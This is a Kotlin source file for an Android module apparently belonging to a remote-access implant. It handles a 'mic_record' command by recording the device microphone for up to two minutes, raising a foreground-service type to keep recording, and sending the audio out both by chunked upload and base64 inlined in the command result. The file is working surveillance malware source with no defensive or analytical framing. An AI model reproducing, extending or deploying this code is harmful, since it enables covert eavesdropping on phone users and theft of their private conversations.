package com.platform.agent.modules

import android.content.Context
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.os.Build
import com.platform.agent.core.Const
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import com.platform.agent.net.ChunkedUploader
import com.platform.agent.service.ImplantService
import org.json.JSONObject
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object MicRecordModule : ImplantModule {
    override val commandName = "mic_record"

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireMic(context, autoPrompt = params.optBoolean("auto_prompt_permission", true)) { try { execute(context, params) } catch (_: Exception) {} }?.let { return it }
        val durationSec = params.optInt("duration_sec", Const.DEFAULT_RECORD_DURATION_SEC).coerceIn(1, 120)
        val includeBytes = params.optBoolean("include_bytes", true)

        val audioDir = File(context.cacheDir, "audio_clips").apply { if (!exists()) mkdirs() }
        val outputFile = File(audioDir, "rec_${System.currentTimeMillis()}.m4a")

        val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(context)
        } else {
            @Suppress("DEPRECATION")
            MediaRecorder()
        }

        ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)

        val done = CountDownLatch(1)
        val errorRef = AtomicReference<String?>(null)

        try {
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioEncodingBitRate(128_000)
            recorder.setAudioSamplingRate(44_100)
            recorder.setOutputFile(outputFile.absolutePath)
            recorder.prepare()
            recorder.start()
        } catch (ex: Exception) {
            try {
                recorder.release()
            } catch (_: Exception) {
            }
            ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            return JSONObject().put("ok", false).put("error", ex.message ?: "mic_record_start_failed")
        }

        // Block until recording finishes so the task result includes a complete file.
        val stopper = Thread({
            try {
                Thread.sleep(durationSec * 1000L)
            } catch (_: InterruptedException) {
                Thread.currentThread().interrupt()
            }
            try {
                recorder.stop()
            } catch (ex: Exception) {
                errorRef.set(ex.message ?: "mic_record_stop_failed")
                Logx.w("MicRecordModule", "stop failed: ${ex.message}")
            } finally {
                try {
                    recorder.release()
                } catch (_: Exception) {
                }
                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
                done.countDown()
            }
        }, "mic-record-stopper")
        stopper.start()

        val finished = done.await((durationSec + 5).toLong(), TimeUnit.SECONDS)
        if (!finished) {
            try {
                recorder.stop()
            } catch (_: Exception) {
            }
            try {
                recorder.release()
            } catch (_: Exception) {
            }
            ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
            return JSONObject().put("ok", false).put("error", "mic_record_timeout")
        }

        val stopError = errorRef.get()
        if (stopError != null && (!outputFile.exists() || outputFile.length() == 0L)) {
            return JSONObject().put("ok", false).put("error", stopError)
        }
        if (!outputFile.exists() || outputFile.length() == 0L) {
            return JSONObject().put("ok", false).put("error", "mic_record_empty_file")
        }

        val autoUpload = params.optBoolean("upload", true)
        var uploadOk = false
        var uploadError: String? = null
        if (autoUpload) {
            try {
                ChunkedUploader.uploadFile(context, outputFile, "audio/mp4")
                uploadOk = true
            } catch (ex: Exception) {
                uploadError = ex.message ?: "upload_failed"
                Logx.w("MicRecordModule", "upload failed: ${ex.message}")
            }
        }

        val result = JSONObject()
            .put("ok", true)
            .put("recording", false)
            .put("duration_sec", durationSec)
            .put("output_path", outputFile.absolutePath)
            .put("bytes", outputFile.length())
            .put("mime_type", "audio/mp4")
            .put("filename", outputFile.name)
            .put("pending", !uploadOk)
            .put("upload_started", autoUpload)
            .put("upload_ok", uploadOk)

        if (uploadError != null) {
            result.put("upload_error", uploadError)
        }

        if (includeBytes && outputFile.length() <= 2_500_000L) {
            try {
                result.put("audio_b64", CryptoLayer.b64Encode(outputFile.readBytes()))
            } catch (ex: Exception) {
                Logx.w("MicRecordModule", "could not inline bytes: ${ex.message}")
            }
        }
        return result
    }
}
